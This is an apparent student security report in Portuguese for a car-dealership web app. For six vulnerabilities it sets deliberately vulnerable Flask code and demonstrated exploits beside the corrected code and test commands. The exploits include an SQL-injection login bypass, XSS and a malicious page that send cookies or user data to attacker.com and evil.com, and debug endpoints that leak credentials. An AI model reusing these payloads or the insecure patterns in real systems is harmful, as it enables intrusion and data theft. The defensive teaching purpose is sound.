# 🔒 Correções de Vulnerabilidades - Sistema Stand de Carros

Este documento detalha como cada vulnerabilidade identificada no sistema foi corrigida na versão segura.

---

## 📋 Índice

1. [SQL Injection](#1-sql-injection)
2. [Cross-Site Scripting (XSS)](#2-cross-site-scripting-xss)
3. [Autenticação Fraca](#3-autenticação-fraca)
4. [Controlo de Acesso Deficiente](#4-controlo-de-acesso-deficiente)
5. [Exposição de Dados Sensíveis](#5-exposição-de-dados-sensíveis)
6. [CORS Permissivo](#6-cors-permissivo)

---

## 1. SQL Injection

### 🔴 Problema Identificado

A versão vulnerável concatenava diretamente os inputs do utilizador nas queries SQL, permitindo que atacantes injetassem código SQL malicioso.

**Localização**: [`backend-vulnerable/app.py`](file:///Users/joaquimmiguel/Downloads/Escola/SS/Prática/Trabalho_pratico/backend-vulnerable/app.py#L38-L78)

**Código Vulnerável**:
```python
# ❌ VULNERABILIDADE: Concatenação direta de strings
@app.route('/api/login', methods=['POST'])
def login():
    data = request.json
    username = data.get('username')
    password = data.get('password')
    
    # Concatenação direta - permite SQL Injection
    query = f"SELECT * FROM users WHERE username = '{username}' AND password_hash = '{password}'"
    cursor.execute(query)
    user = cursor.fetchone()
```

**Exploit Demonstrado**:
```bash
# Login bypass usando SQL Injection
Username: admin' OR '1'='1
Password: qualquer_coisa

# Query resultante:
# SELECT * FROM users WHERE username = 'admin' OR '1'='1' AND password_hash = 'qualquer_coisa'
# A condição '1'='1' é sempre verdadeira, permitindo acesso sem password válida
```

### ✅ Correção Implementada

**Localização**: [`backend-secure/app.py`](file:///Users/joaquimmiguel/Downloads/Escola/SS/Prática/Trabalho_pratico/backend-secure/app.py#L139-L191)

**Código Seguro**:
```python
# ✅ CORREÇÃO: Prepared statements com parâmetros
@app.route('/api/login', methods=['POST'])
def login():
    data = request.json
    username = data.get('username')
    password = data.get('password')
    
    # Validação de input
    if not username or not password:
        return jsonify({'error': 'Username e password são obrigatórios'}), 400
    
    conn = get_db_connection()
    cursor = conn.cursor(dictionary=True)
    
    # ✅ Prepared statement - previne SQL Injection
    cursor.execute("SELECT * FROM users WHERE username = %s", (username,))
    user = cursor.fetchone()
    
    if not user:
        return jsonify({'error': 'Credenciais inválidas'}), 401
    
    # ✅ Verificação segura de password com bcrypt
    if bcrypt.checkpw(password.encode('utf-8'), user['password_hash'].encode('utf-8')):
        token = generate_token(user['id'], user['username'], user['role'])
        return jsonify({'success': True, 'token': token, 'user': {...}})
    
    return jsonify({'error': 'Credenciais inválidas'}), 401
```

### 🛡️ Técnicas de Proteção Aplicadas

1. **Prepared Statements**: Uso de parâmetros (`%s`) em vez de concatenação de strings
2. **Separação de Dados e Código**: O MySQL trata os parâmetros como dados, não como código SQL
3. **Validação de Input**: Verificação de campos obrigatórios antes de processar
4. **Bcrypt para Passwords**: Hash seguro em vez de comparação direta de texto

### 🧪 Teste de Validação

```bash
# Tentativa de SQL Injection no backend seguro
curl -X POST http://localhost:5001/api/login \
  -H "Content-Type: application/json" \
  -d '{"username":"admin'\'' OR '\''1'\''='\''1","password":"teste"}'

# Resultado esperado: {"error": "Credenciais inválidas"}
# O input malicioso é tratado como string literal, não como código SQL
```

---

## 2. Cross-Site Scripting (XSS)

### 🔴 Problema Identificado

A aplicação aceitava e renderizava HTML/JavaScript nos comentários sem qualquer sanitização, permitindo ataques XSS.

**Localização**: [`backend-vulnerable/app.py`](file:///Users/joaquimmiguel/Downloads/Escola/SS/Prática/Trabalho_pratico/backend-vulnerable/app.py#L298-L319)

**Código Vulnerável**:
```python
# ❌ VULNERABILIDADE: Aceita qualquer conteúdo sem sanitização
@app.route('/api/vehicles/<int:vehicle_id>/comments', methods=['POST'])
def add_comment(vehicle_id):
    data = request.json
    
    # Aceita HTML/JavaScript diretamente
    comment = {
        'author': data.get('author', 'Anónimo'),
        'text': data.get('text', ''),  # ❌ Sem sanitização!
        'created_at': datetime.now().isoformat()
    }
    
    vehicle_comments[vehicle_id].append(comment)
    return jsonify(comment), 201
```

**Exploit Demonstrado**:
```html
<!-- Comentário malicioso -->
<img src=x onerror="alert('XSS - Cookie roubado: ' + document.cookie)">

<!-- Ou script direto -->
<script>
  fetch('https://attacker.com/steal?cookie=' + document.cookie);
</script>
```

### ✅ Correção Implementada

**Localização**: [`backend-secure/app.py`](file:///Users/joaquimmiguel/Downloads/Escola/SS/Prática/Trabalho_pratico/backend-secure/app.py#L443-L470)

**Código Seguro**:
```python
import html

def sanitize_html(text):
    """
    ✅ CORREÇÃO: Sanitiza HTML para prevenir XSS
    Converte caracteres especiais em entidades HTML
    """
    if not text:
        return ''
    return html.escape(text)

@app.route('/api/vehicles/<int:vehicle_id>/comments', methods=['POST'])
def add_comment(vehicle_id):
    data = request.json
    
    # ✅ Sanitiza todos os campos de input
    author = sanitize_html(data.get('author', 'Anónimo'))
    text = sanitize_html(data.get('text', ''))
    
    # ✅ Validação adicional de tamanho
    if len(text) > 1000:
        return jsonify({'error': 'Comentário muito longo (máx. 1000 caracteres)'}), 400
    
    if not text.strip():
        return jsonify({'error': 'Comentário não pode estar vazio'}), 400
    
    comment = {
        'author': author,
        'text': text,
        'created_at': datetime.utcnow().isoformat()
    }
    
    vehicle_comments[vehicle_id].append(comment)
    
    log_action(
        request.user.get('user_id') if hasattr(request, 'user') else None,
        'COMMENT_ADDED',
        f'Comentário adicionado ao veículo {vehicle_id}',
        request.remote_addr
    )
    
    return jsonify(comment), 201
```

### 🛡️ Técnicas de Proteção Aplicadas

1. **HTML Escaping**: Função `html.escape()` converte caracteres especiais:
   - `<` → `&lt;`
   - `>` → `&gt;`
   - `"` → `&quot;`
   - `'` → `&#x27;`
   - `&` → `&amp;`

2. **Validação de Tamanho**: Limite de 1000 caracteres para prevenir DoS
3. **Validação de Conteúdo**: Rejeita comentários vazios
4. **Logging**: Registo de todas as ações para auditoria

### 🧪 Teste de Validação

```bash
# Tentativa de XSS no backend seguro
curl -X POST http://localhost:5001/api/vehicles/1/comments \
  -H "Content-Type: application/json" \
  -H "Authorization: Bearer <TOKEN>" \
  -d '{
    "author": "Hacker",
    "text": "<img src=x onerror=\"alert(\"XSS\")\">"
  }'

# Resultado: O texto é escapado e armazenado como:
# "&lt;img src=x onerror=&quot;alert(&quot;XSS&quot;)&quot;&gt;"
# Quando renderizado no browser, aparece como texto, não executa código
```

---

## 3. Autenticação Fraca

### 🔴 Problema Identificado

A versão vulnerável tinha múltiplas falhas críticas de autenticação:

1. **Passwords em texto simples** na base de dados
2. **Tokens sem assinatura** criptográfica (MD5 simples)
3. **Sessões sem expiração** (válidas até reiniciar servidor)

**Localização**: [`backend-vulnerable/app.py`](file:///Users/joaquimmiguel/Downloads/Escola/SS/Prática/Trabalho_pratico/backend-vulnerable/app.py#L38-L78)

**Código Vulnerável**:
```python
# ❌ VULNERABILIDADE 1: Passwords em texto simples
# Na base de dados:
INSERT INTO users (username, password_hash, role) 
VALUES ('admin', 'admin123', 'ADMIN');  -- ❌ Texto simples!

# ❌ VULNERABILIDADE 2: Tokens MD5 simples
import secrets

@app.route('/api/login', methods=['POST'])
def login():
    # ... verificação de credenciais ...
    
    # Gera token aleatório sem assinatura
    token = secrets.token_hex(16)  # ❌ Apenas 16 bytes aleatórios
    
    # ❌ VULNERABILIDADE 3: Sessão sem expiração
    active_sessions[token] = {
        'user_id': user['id'],
        'username': user['username'],
        'role': user['role']
        # ❌ Sem campo 'expires_at'!
    }
    
    return jsonify({'token': token, 'user': user})
```

**Problemas de Segurança**:
```bash
# 1. Passwords visíveis na BD
mysql> SELECT username, password_hash FROM users;
+----------+---------------+
| username | password_hash |
+----------+---------------+
| admin    | admin123      |  ← ❌ Texto simples!
| joao     | user123       |  ← ❌ Texto simples!
+----------+---------------+

# 2. Tokens não expiram
# Token gerado às 10:00 continua válido às 23:59 (até reiniciar servidor)

# 3. Tokens podem ser forjados
# Qualquer string de 32 caracteres hex pode ser testada
```

### ✅ Correção Implementada

**Localização**: [`backend-secure/app.py`](file:///Users/joaquimmiguel/Downloads/Escola/SS/Prática/Trabalho_pratico/backend-secure/app.py#L139-L191)

**Código Seguro**:
```python
import bcrypt
import jwt
from datetime import datetime, timedelta

# ✅ Configuração segura
JWT_SECRET = os.getenv('JWT_SECRET')  # Chave secreta do .env
JWT_ALGORITHM = 'HS256'
JWT_EXPIRATION_MINUTES = 60  # Tokens expiram em 1 hora

# ✅ CORREÇÃO 1: Hash de passwords com bcrypt
def hash_password(password):
    """Gera hash bcrypt com salt automático"""
    return bcrypt.hashpw(password.encode('utf-8'), bcrypt.gensalt()).decode('utf-8')

# Na base de dados:
# INSERT INTO users (username, password_hash, role) 
# VALUES ('admin', '$2b$12$LQv3c1yqBWVHxkd0LHAkCOYz6TtxMQJqhN8/LewY5NU7tr6MQ.emy', 'ADMIN');

# ✅ CORREÇÃO 2: Tokens JWT com assinatura
def generate_token(user_id, username, role):
    """Gera JWT token seguro com expiração"""
    payload = {
        'user_id': user_id,
        'username': username,
        'role': role,
        'exp': datetime.utcnow() + timedelta(minutes=JWT_EXPIRATION_MINUTES),  # ✅ Expiração
        'iat': datetime.utcnow()  # Issued at
    }
    return jwt.encode(payload, JWT_SECRET, algorithm=JWT_ALGORITHM)

# ✅ CORREÇÃO 3: Verificação de tokens JWT
def verify_token(token):
    """Verifica e decodifica JWT token"""
    try:
        payload = jwt.decode(token, JWT_SECRET, algorithms=[JWT_ALGORITHM])
        return payload
    except jwt.ExpiredSignatureError:
        return None  # Token expirado
    except jwt.InvalidTokenError:
        return None  # Token inválido

@app.route('/api/login', methods=['POST'])
def login():
    data = request.json
    username = data.get('username')
    password = data.get('password')
    
    # Buscar utilizador
    cursor.execute("SELECT * FROM users WHERE username = %s", (username,))
    user = cursor.fetchone()
    
    if not user:
        log_action(None, 'LOGIN_FAILED', f'Username não encontrado: {username}', request.remote_addr)
        return jsonify({'error': 'Credenciais inválidas'}), 401
    
    # ✅ Verificar password com bcrypt
    if not bcrypt.checkpw(password.encode('utf-8'), user['password_hash'].encode('utf-8')):
        log_action(user['id'], 'LOGIN_FAILED', 'Password incorreta', request.remote_addr)
        return jsonify({'error': 'Credenciais inválidas'}), 401
    
    # ✅ Gerar token JWT seguro
    token = generate_token(user['id'], user['username'], user['role'])
    
    log_action(user['id'], 'LOGIN_SUCCESS', 'Login bem-sucedido', request.remote_addr)
    
    return jsonify({
        'success': True,
        'token': token,
        'user': {
            'id': user['id'],
            'username': user['username'],
            'role': user['role']
            # ✅ NÃO retorna password_hash
        }
    })
```

### 🛡️ Técnicas de Proteção Aplicadas

#### 1. Bcrypt para Passwords
- **Salt automático**: Cada password tem um salt único
- **Custo adaptativo**: Pode aumentar a complexidade com o tempo
- **Resistente a rainbow tables**: Salt torna pré-computação inútil

```python
# Exemplo de hash bcrypt:
# $2b$12$LQv3c1yqBWVHxkd0LHAkCOYz6TtxMQJqhN8/LewY5NU7tr6MQ.emy
# │  │   │                                                        │
# │  │   └─ Salt (22 caracteres)                                 │
# │  └───── Custo (2^12 = 4096 iterações)                        │
# └──────── Algoritmo (bcrypt versão 2b)                          │
#                                                                 │
#                                                    Hash (31 caracteres)
```

#### 2. JWT (JSON Web Tokens)
- **Assinatura criptográfica**: HMAC-SHA256 com chave secreta
- **Expiração automática**: Tokens inválidos após tempo definido
- **Stateless**: Não precisa armazenar sessões no servidor

```python
# Estrutura de um JWT:
# eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJ1c2VyX2lkIjoxLCJ1c2VybmFtZSI6ImFkbWluIiwicm9sZSI6IkFETUlOIiwiZXhwIjoxNzM1NDc2NDAwfQ.signature
# │                                      │                                                                                          │
# └─ Header (algoritmo e tipo)           └─ Payload (dados do utilizador + expiração)                                              └─ Signature (HMAC-SHA256)
```

#### 3. Logging de Segurança
- Registo de logins bem-sucedidos e falhados
- Tracking de tentativas de acesso suspeitas
- Auditoria completa para análise forense

### 🧪 Teste de Validação

```bash
# 1. Verificar hash de passwords na BD
mysql -u root -p car_dealership_secure -e "SELECT username, password_hash FROM users;"
# Resultado: Hashes bcrypt ($2b$12$...)

# 2. Testar expiração de token
TOKEN=$(curl -s -X POST http://localhost:5001/api/login \
  -H "Content-Type: application/json" \
  -d '{"username":"joao","password":"user123"}' \
  | jq -r '.token')

# Decodificar token (sem verificar assinatura)
echo $TOKEN | cut -d'.' -f2 | base64 -d | jq
# Resultado mostra campo "exp" (timestamp de expiração)

# 3. Usar token expirado (após 60 minutos)
curl -H "Authorization: Bearer $TOKEN" http://localhost:5001/api/profile
# Resultado: {"error": "Token inválido ou expirado"}
```

---

## 4. Controlo de Acesso Deficiente

### 🔴 Problema Identificado

A versão vulnerável apenas verificava se o utilizador estava autenticado, mas **não verificava o role** (ADMIN vs USER). Qualquer utilizador autenticado podia executar ações administrativas.

**Localização**: [`backend-vulnerable/app.py`](file:///Users/joaquimmiguel/Downloads/Escola/SS/Prática/Trabalho_pratico/backend-vulnerable/app.py#L145-L180)

**Código Vulnerável**:
```python
# ❌ VULNERABILIDADE: Escalação de privilégios
@app.route('/api/admin/vehicles', methods=['POST'])
def create_vehicle():
    token = request.headers.get('Authorization', '').replace('Bearer ', '')
    
    # ❌ Apenas verifica se está autenticado
    if token not in active_sessions:
        return jsonify({'error': 'Não autenticado'}), 401
    
    # ❌ NÃO verifica se user.role == 'ADMIN'!
    # Qualquer USER autenticado pode criar veículos
    
    data = request.json
    conn = get_db_connection()
    cursor = conn.cursor()
    
    cursor.execute("""
        INSERT INTO vehicles (brand, model, year, price, mileage, fuel_type, transmission)
        VALUES (%s, %s, %s, %s, %s, %s, %s)
    """, (data['brand'], data['model'], data['year'], data['price'], 
          data.get('mileage', 0), data.get('fuel_type', 'Gasolina'), 
          data.get('transmission', 'Manual')))
    
    conn.commit()
    return jsonify({'success': True}), 201
```

**Exploit Demonstrado**:
```bash
# 1. Login como USER normal (não ADMIN)
curl -X POST http://localhost:5002/api/login \
  -H "Content-Type: application/json" \
  -d '{"username":"joao","password":"user123"}'

# Resposta: {"token": "abc123...", "user": {"role": "USER"}}

# 2. Usar token de USER para criar veículo (ação de ADMIN)
curl -X POST http://localhost:5002/api/admin/vehicles \
  -H "Authorization: abc123..." \
  -H "Content-Type: application/json" \
  -d '{
    "brand": "Hacker",
    "model": "Unauthorized",
    "year": 2024,
    "price": 1
  }'

# ✅ Sucesso! USER conseguiu criar veículo (escalação de privilégios)
```

### ✅ Correção Implementada

**Localização**: [`backend-secure/app.py`](file:///Users/joaquimmiguel/Downloads/Escola/SS/Prática/Trabalho_pratico/backend-secure/app.py#L287-L329)

**Código Seguro**:
```python
from functools import wraps

# ✅ CORREÇÃO: Decorator para exigir role ADMIN
def require_admin(f):
    """
    Decorator que verifica se o utilizador tem role ADMIN
    Aplica-se a todos os endpoints administrativos
    """
    @wraps(f)
    def decorated_function(*args, **kwargs):
        # 1. Obter token do header Authorization
        token = request.headers.get('Authorization', '').replace('Bearer ', '')
        
        if not token:
            return jsonify({'error': 'Token não fornecido'}), 401
        
        # 2. Verificar e decodificar token JWT
        payload = verify_token(token)
        if not payload:
            return jsonify({'error': 'Token inválido ou expirado'}), 401
        
        # 3. ✅ VERIFICAR ROLE ADMIN
        if payload.get('role') != 'ADMIN':
            # Registar tentativa de acesso não autorizado
            log_action(
                payload.get('user_id'),
                'UNAUTHORIZED_ACCESS_ATTEMPT',
                f'Tentativa de acesso a recurso admin: {request.path}',
                request.remote_addr
            )
            return jsonify({
                'error': 'Acesso negado. Requer privilégios de administrador'
            }), 403  # ✅ 403 Forbidden (não 401)
        
        # 4. Anexar dados do utilizador ao request
        request.user = payload
        return f(*args, **kwargs)
    
    return decorated_function

# ✅ Aplicar decorator a todos os endpoints administrativos
@app.route('/api/admin/vehicles', methods=['POST'])
@require_admin  # ✅ Requer role ADMIN
def create_vehicle():
    """Criar veículo - apenas ADMIN"""
    data = request.json
    
    # Validação de dados
    required_fields = ['brand', 'model', 'year', 'price']
    for field in required_fields:
        if field not in data:
            return jsonify({'error': f'Campo obrigatório: {field}'}), 400
    
    conn = get_db_connection()
    cursor = conn.cursor()
    
    cursor.execute("""
        INSERT INTO vehicles (brand, model, year, price, mileage, fuel_type, transmission)
        VALUES (%s, %s, %s, %s, %s, %s, %s)
    """, (data['brand'], data['model'], data['year'], data['price'],
          data.get('mileage', 0), data.get('fuel_type', 'Gasolina'),
          data.get('transmission', 'Manual')))
    
    vehicle_id = cursor.lastrowid
    conn.commit()
    
    # ✅ Logging de ação administrativa
    log_action(
        request.user['user_id'],
        'VEHICLE_CREATED',
        f'Veículo criado: {data["brand"]} {data["model"]} (ID: {vehicle_id})',
        request.remote_addr
    )
    
    cursor.close()
    conn.close()
    
    return jsonify({'success': True, 'vehicle_id': vehicle_id}), 201

# ✅ Aplicar a TODOS os endpoints administrativos
@app.route('/api/admin/vehicles/<int:vehicle_id>', methods=['PUT'])
@require_admin
def update_vehicle(vehicle_id):
    """Atualizar veículo - apenas ADMIN"""
    # ...

@app.route('/api/admin/vehicles/<int:vehicle_id>', methods=['DELETE'])
@require_admin
def delete_vehicle(vehicle_id):
    """Apagar veículo - apenas ADMIN"""
    # ...

@app.route('/api/admin/users', methods=['GET'])
@require_admin
def get_users():
    """Listar utilizadores - apenas ADMIN"""
    # ...
```

### 🛡️ Técnicas de Proteção Aplicadas

1. **Decorator Pattern**: Reutilização de lógica de autorização
2. **Verificação de Role**: Validação explícita de `role == 'ADMIN'`
3. **Códigos HTTP Corretos**:
   - `401 Unauthorized`: Token inválido/ausente
   - `403 Forbidden`: Token válido mas sem permissões
4. **Logging de Tentativas**: Auditoria de acessos não autorizados
5. **Fail-Safe**: Por defeito nega acesso (whitelist, não blacklist)

### 🧪 Teste de Validação

```bash
# 1. Login como USER (joao)
TOKEN_USER=$(curl -s -X POST http://localhost:5001/api/login \
  -H "Content-Type: application/json" \
  -d '{"username":"joao","password":"user123"}' \
  | jq -r '.token')

# 2. Tentar criar veículo com token de USER
curl -X POST http://localhost:5001/api/admin/vehicles \
  -H "Authorization: Bearer $TOKEN_USER" \
  -H "Content-Type: application/json" \
  -d '{
    "brand": "Hacker",
    "model": "Unauthorized",
    "year": 2024,
    "price": 1
  }'

# Resultado esperado:
# {
#   "error": "Acesso negado. Requer privilégios de administrador"
# }
# HTTP Status: 403 Forbidden

# 3. Verificar logging
mysql -u root -p car_dealership_secure -e "
  SELECT * FROM security_logs 
  WHERE action = 'UNAUTHORIZED_ACCESS_ATTEMPT' 
  ORDER BY created_at DESC LIMIT 1;
"
# Resultado: Registo da tentativa de acesso não autorizado

# 4. Login como ADMIN e tentar novamente
TOKEN_ADMIN=$(curl -s -X POST http://localhost:5001/api/login \
  -H "Content-Type: application/json" \
  -d '{"username":"admin","password":"admin123"}' \
  | jq -r '.token')

curl -X POST http://localhost:5001/api/admin/vehicles \
  -H "Authorization: Bearer $TOKEN_ADMIN" \
  -H "Content-Type: application/json" \
  -d '{
    "brand": "Tesla",
    "model": "Model 3",
    "year": 2024,
    "price": 45000
  }'

# Resultado esperado:
# {"success": true, "vehicle_id": 123}
# HTTP Status: 201 Created
```

---

## 5. Exposição de Dados Sensíveis

### 🔴 Problema Identificado

A versão vulnerável expunha dados sensíveis através de múltiplos vetores:

1. **Endpoint `/api/users`**: Retornava passwords de todos os utilizadores (público!)
2. **Endpoint `/api/debug/sessions`**: Expunha todos os tokens de sessão ativos
3. **Endpoint `/api/debug/config`**: Expunha credenciais da base de dados

**Localização**: [`backend-vulnerable/app.py`](file:///Users/joaquimmiguel/Downloads/Escola/SS/Prática/Trabalho_pratico/backend-vulnerable/app.py#L245-L341)

**Código Vulnerável**:
```python
# ❌ VULNERABILIDADE 1: Endpoint público expõe passwords
@app.route('/api/users', methods=['GET'])
def get_users():
    """
    VULNERABILIDADE: Endpoint PÚBLICO que expõe dados sensíveis
    Qualquer pessoa pode aceder sem autenticação!
    """
    conn = get_db_connection()
    cursor = conn.cursor(dictionary=True)
    
    # ❌ Retorna TODOS os campos, incluindo password_hash
    cursor.execute("SELECT * FROM users")
    users = cursor.fetchall()
    
    cursor.close()
    conn.close()
    
    return jsonify(users)  # ❌ Expõe password_hash!

# ❌ VULNERABILIDADE 2: Endpoint de debug expõe sessões
@app.route('/api/debug/sessions', methods=['GET'])
def debug_sessions():
    """
    VULNERABILIDADE: Expõe TODOS os tokens de sessão ativos
    Permite session hijacking!
    """
    return jsonify(active_sessions)  # ❌ Expõe todos os tokens válidos!

# ❌ VULNERABILIDADE 3: Endpoint de debug expõe configuração
@app.route('/api/debug/config', methods=['GET'])
def debug_config():
    """
    VULNERABILIDADE: Expõe credenciais da base de dados
    """
    return jsonify({
        'database': DB_CONFIG,  # ❌ Expõe host, user, password da BD!
        'environment': dict(os.environ)  # ❌ Expõe TODAS as variáveis de ambiente!
    })
```

**Exploit Demonstrado**:
```bash
# 1. Roubar passwords de utilizadores
curl http://localhost:5002/api/users
# Resultado:
# [
#   {
#     "id": 1,
#     "username": "admin",
#     "password_hash": "admin123",  ← ❌ Exposto!
#     "role": "ADMIN",
#     "email": "admin@example.com"
#   },
#   {
#     "id": 2,
#     "username": "joao",
#     "password_hash": "user123",  ← ❌ Exposto!
#     "role": "USER",
#     "email": "joao@example.com"
#   }
# ]

# 2. Roubar tokens de sessão (session hijacking)
curl http://localhost:5002/api/debug/sessions
# Resultado:
# {
#   "abc123def456": {
#     "user_id": 1,
#     "username": "admin",
#     "role": "ADMIN"
#   },
#   "xyz789uvw012": {
#     "user_id": 2,
#     "username": "joao",
#     "role": "USER"
#   }
# }
# ← ❌ Atacante pode usar estes tokens para se fazer passar por outros utilizadores!

# 3. Roubar credenciais da base de dados
curl http://localhost:5002/api/debug/config
# Resultado:
# {
#   "database": {
#     "host": "localhost",
#     "user": "root",
#     "password": "root123",  ← ❌ Password da BD exposta!
#     "database": "car_dealership"
#   },
#   "environment": {
#     "DB_PASSWORD": "root123",
#     "SECRET_KEY": "super_secret_key",
#     ...
#   }
# }
# ← ❌ Atacante pode aceder diretamente à base de dados!
```

### ✅ Correção Implementada

**Localização**: [`backend-secure/app.py`](file:///Users/joaquimmiguel/Downloads/Escola/SS/Prática/Trabalho_pratico/backend-secure/app.py#L415-L488)

**Código Seguro**:
```python
# ✅ CORREÇÃO 1: Endpoint protegido e sem password_hash
@app.route('/api/admin/users', methods=['GET'])
@require_admin  # ✅ Apenas ADMIN pode aceder
def get_users():
    """
    Lista utilizadores - apenas ADMIN
    NÃO retorna password_hash
    """
    conn = get_db_connection()
    cursor = conn.cursor(dictionary=True)
    
    # ✅ SELECT explícito SEM password_hash
    cursor.execute("""
        SELECT id, username, role, email, created_at 
        FROM users
    """)
    users = cursor.fetchall()
    
    cursor.close()
    conn.close()
    
    # ✅ Logging de acesso a dados sensíveis
    log_action(
        request.user['user_id'],
        'USERS_LIST_ACCESSED',
        'Lista de utilizadores acedida',
        request.remote_addr
    )
    
    return jsonify(users)

# ✅ CORREÇÃO 2: Endpoints de debug REMOVIDOS
# /api/debug/sessions - REMOVIDO
# /api/debug/config - REMOVIDO

# ✅ Apenas endpoint de health check (sem informação sensível)
@app.route('/api/health', methods=['GET'])
def health_check():
    """
    Endpoint de health check
    Retorna apenas status básico, sem informação sensível
    """
    return jsonify({
        'status': 'healthy',
        'timestamp': datetime.utcnow().isoformat()
        # ✅ NÃO retorna versões, configurações, ou dados internos
    })

# ✅ CORREÇÃO 3: Filtragem de dados em todos os endpoints
@app.route('/api/profile', methods=['GET'])
@require_auth  # Requer autenticação
def get_profile():
    """Retorna perfil do utilizador autenticado"""
    token = request.headers.get('Authorization', '').replace('Bearer ', '')
    payload = verify_token(token)
    
    if not payload:
        return jsonify({'error': 'Token inválido'}), 401
    
    conn = get_db_connection()
    cursor = conn.cursor(dictionary=True)
    
    # ✅ SELECT explícito sem password_hash
    cursor.execute("""
        SELECT id, username, role, email, created_at
        FROM users
        WHERE id = %s
    """, (payload['user_id'],))
    
    user = cursor.fetchone()
    cursor.close()
    conn.close()
    
    if not user:
        return jsonify({'error': 'Utilizador não encontrado'}), 404
    
    return jsonify(user)
```

### 🛡️ Técnicas de Proteção Aplicadas

1. **Princípio do Menor Privilégio**:
   - Endpoints sensíveis requerem autenticação + role ADMIN
   - Utilizadores só acedem aos seus próprios dados

2. **Filtragem Explícita de Campos**:
   - `SELECT id, username, role, email` em vez de `SELECT *`
   - Nunca retornar `password_hash`, mesmo com hash

3. **Remoção de Endpoints de Debug**:
   - Sem `/api/debug/*` em produção
   - Health check apenas com informação não-sensível

4. **Logging de Acessos**:
   - Auditoria de quem acede a dados de utilizadores
   - Detecção de padrões suspeitos

5. **Separação de Ambientes**:
   - Configurações sensíveis em variáveis de ambiente
   - Nunca expor configurações via API

### 🧪 Teste de Validação

```bash
# 1. Tentar aceder endpoint de utilizadores sem autenticação
curl http://localhost:5001/api/admin/users
# Resultado: {"error": "Token não fornecido"}
# HTTP Status: 401 Unauthorized

# 2. Tentar aceder com token de USER
TOKEN_USER=$(curl -s -X POST http://localhost:5001/api/login \
  -H "Content-Type: application/json" \
  -d '{"username":"joao","password":"user123"}' \
  | jq -r '.token')

curl -H "Authorization: Bearer $TOKEN_USER" http://localhost:5001/api/admin/users
# Resultado: {"error": "Acesso negado. Requer privilégios de administrador"}
# HTTP Status: 403 Forbidden

# 3. Aceder com token de ADMIN
TOKEN_ADMIN=$(curl -s -X POST http://localhost:5001/api/login \
  -H "Content-Type: application/json" \
  -d '{"username":"admin","password":"admin123"}' \
  | jq -r '.token')

curl -H "Authorization: Bearer $TOKEN_ADMIN" http://localhost:5001/api/admin/users | jq
# Resultado:
# [
#   {
#     "id": 1,
#     "username": "admin",
#     "role": "ADMIN",
#     "email": "admin@example.com",
#     "created_at": "2024-01-01T00:00:00"
#     // ✅ SEM password_hash!
#   },
#   ...
# ]

# 4. Tentar aceder endpoints de debug (devem retornar 404)
curl http://localhost:5001/api/debug/sessions
curl http://localhost:5001/api/debug/config
# Resultado: 404 Not Found (endpoints não existem)

# 5. Health check (público, sem dados sensíveis)
curl http://localhost:5001/api/health | jq
# Resultado:
# {
#   "status": "healthy",
#   "timestamp": "2024-12-29T12:00:00"
# }
```

---

## 6. CORS Permissivo

### 🔴 Problema Identificado

A versão vulnerável permitia requisições de **qualquer origem** (`*`), permitindo que sites maliciosos fizessem pedidos à API em nome de utilizadores autenticados.

**Localização**: [`backend-vulnerable/app.py`](file:///Users/joaquimmiguel/Downloads/Escola/SS/Prática/Trabalho_pratico/backend-vulnerable/app.py#L15-L20)

**Código Vulnerável**:
```python
from flask_cors import CORS

# ❌ VULNERABILIDADE: Permite TODAS as origens
CORS(app)  # Por defeito: origins="*"

# Equivalente a:
CORS(app, resources={
    r"/*": {
        "origins": "*",  # ❌ Aceita qualquer site!
        "methods": ["GET", "POST", "PUT", "DELETE", "OPTIONS"],
        "allow_headers": ["Content-Type", "Authorization"]
    }
})
```

**Exploit Demonstrado**:

Um atacante cria um site malicioso (`https://evil.com`) com o seguinte código:

```html
<!-- https://evil.com/steal-data.html -->
<!DOCTYPE html>
<html>
<head>
    <title>Promoção Incrível!</title>
</head>
<body>
    <h1>Parabéns! Ganhou um prémio!</h1>
    <p>Clique no botão para reclamar...</p>
    <button onclick="stealData()">Reclamar Prémio</button>
    
    <script>
        async function stealData() {
            // ❌ Backend vulnerável permite este pedido!
            const response = await fetch('http://localhost:5002/api/users', {
                method: 'GET',
                credentials: 'include'  // Envia cookies/tokens do utilizador
            });
            
            const users = await response.json();
            
            // Enviar dados roubados para servidor do atacante
            await fetch('https://evil.com/collect', {
                method: 'POST',
                body: JSON.stringify(users)
            });
            
            alert('Prémio reclamado!');
        }
    </script>
</body>
</html>
```

**Cenário de Ataque**:
1. Vítima faz login no sistema legítimo (`http://localhost:3000`)
2. Vítima visita site malicioso (`https://evil.com`)
3. Site malicioso faz pedido à API (`http://localhost:5002/api/users`)
4. **Backend vulnerável permite o pedido** (CORS permissivo)
5. Dados sensíveis são enviados para o atacante

### ✅ Correção Implementada

**Localização**: [`backend-secure/app.py`](file:///Users/joaquimmiguel/Downloads/Escola/SS/Prática/Trabalho_pratico/backend-secure/app.py#L37-L47)

**Código Seguro**:
```python
from flask_cors import CORS
import os

# ✅ CORREÇÃO: Lista explícita de origens permitidas
ALLOWED_ORIGINS = os.getenv('ALLOWED_ORIGINS', 'http://localhost:3000').split(',')

# ✅ Configuração restritiva de CORS
CORS(app, resources={
    r"/api/*": {
        "origins": ALLOWED_ORIGINS,  # ✅ Apenas origens específicas
        "methods": ["GET", "POST", "PUT", "DELETE"],  # ✅ Sem OPTIONS desnecessário
        "allow_headers": ["Content-Type", "Authorization"],
        "expose_headers": ["Content-Type", "Authorization"],
        "supports_credentials": True,  # ✅ Permite cookies/tokens
        "max_age": 3600  # Cache de preflight por 1 hora
    }
})

# ✅ Logging de requisições CORS rejeitadas
@app.after_request
def log_cors_violations(response):
    """Registar tentativas de acesso de origens não permitidas"""
    origin = request.headers.get('Origin')
    
    if origin and origin not in ALLOWED_ORIGINS:
        log_action(
            None,
            'CORS_VIOLATION',
            f'Tentativa de acesso de origem não permitida: {origin}',
            request.remote_addr
        )
    
    return response
```

**Configuração no `.env`**:
```env
# Desenvolvimento
ALLOWED_ORIGINS=http://localhost:3000

# Produção (múltiplas origens)
ALLOWED_ORIGINS=https://app.example.com,https://admin.example.com
```

### 🛡️ Técnicas de Proteção Aplicadas

1. **Whitelist de Origens**:
   - Apenas origens explicitamente permitidas
   - Configurável via variável de ambiente

2. **Restrição de Métodos HTTP**:
   - Apenas métodos necessários (GET, POST, PUT, DELETE)
   - Sem métodos perigosos (TRACE, CONNECT)

3. **Headers Específicos**:
   - Apenas headers necessários são permitidos
   - Previne injeção de headers maliciosos

4. **Credentials Support**:
